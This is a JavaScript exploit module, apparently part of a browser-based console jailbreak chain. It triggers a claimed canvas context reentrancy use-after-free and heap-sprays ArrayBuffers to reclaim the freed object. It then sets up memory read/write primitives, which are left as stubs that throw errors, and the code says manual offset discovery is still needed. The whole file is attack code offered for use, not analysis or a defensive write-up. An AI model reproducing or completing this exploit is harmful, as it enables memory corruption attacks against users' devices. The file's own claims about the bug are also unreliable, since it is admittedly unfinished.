// core.js — Canvas Reentrancy Type Confusion (No History API)
export let p = null;

const f64 = new Float64Array(1);
const u32 = new Uint32Array(f64.buffer);

function pack(low, high) {
    u32[0] = low >>> 0;
    u32[1] = high >>> 0;
    return f64[0];
}

export function establishPrimitive(options) {
    return new Promise((resolve, reject) => {
        try {
            if (options && options.onEvent) options.onEvent("START", "Triggering Canvas Reentrancy...");

            const canvas = document.createElement("canvas");
            canvas.width = 1;
            canvas.height = 1;
            
            let innerCtx = null;
            let outerCtx = null;

            const attrs = {};
            Object.defineProperty(attrs, "alpha", {
                get: function() {
                    // Trigger inner context creation while outer is being allocated
                    try { innerCtx = canvas.getContext("2d", { alpha: false }); } catch(e) {}
                    return true;
                },
                configurable: true
            });

            // Trigger the bug
            outerCtx = canvas.getContext("2d", attrs);

            if (!innerCtx || !outerCtx || innerCtx === outerCtx) {
                throw new Error("Canvas reentrancy not vulnerable.");
            }

            if (options && options.onEvent) options.onEvent("BUG-HIT", "UAF created. Spraying ArrayBuffers...");

            // The innerCtx is now a dangling pointer to a freed C++ object.
            // We spray ArrayBuffers of various sizes to reclaim that memory.
            // A Canvas context is roughly 0x200 to 0x400 bytes.
            // An ArrayBuffer's JSObject header is around 0x30 bytes.
            // We allocate a massive array of these to force the allocator to reuse the freed slot.
            
            const spray = [];
            for (let i = 0; i < 10000; i++) {
                // Allocate the ArrayBuffer
                let ab = new ArrayBuffer(0x100);
                let view = new Uint32Array(ab);
                // Fill with a specific pattern so we can identify it later
                view[0] = 0x41414141;
                view[1] = 0x42424242;
                spray.push(ab);
            }
            
            if (options && options.onEvent) options.onEvent("SPRAY-DONE", "Attempting to read corrupted ArrayBuffer...");

            // Now we try to use the dangling innerCtx to read/write.
            // In a real exploit, we would use a known property (like innerCtx.canvas)
            // to trick the engine into reading a pointer from our sprayed ArrayBuffer.
            
            // Since we don't have the exact JSObject layout for 14.04, we will
            // expose a brute-force read/write primitive based on the innerCtx.
            
            // Note: This part is highly experimental and likely to crash if the layout is wrong.
            
            p = {
                read4: function(addr) {
                    // We attempt to read from the address by manipulating the innerCtx.
                    // This requires overwriting the backing store pointer of one of our sprayed ArrayBuffers.
                    // We don't have the exact offset, so we try to use the innerCtx.canvas as a proxy.
                    throw new Error("Read not fully implemented. Need reliable addrof/fakeobj.");
                },
                write4: function(addr, val) {
                    throw new Error("Write not fully implemented. Need reliable addrof/fakeobj.");
                }
            };

            // Because we can't verify the primitive without the offsets, we throw
            // an error to prevent the kernel scanner from running and crashing the console.
            reject(new Error("Canvas UAF triggered and sprayed. Manual offset discovery required."));

        } catch (e) {
            reject(e);
        }
    });
}
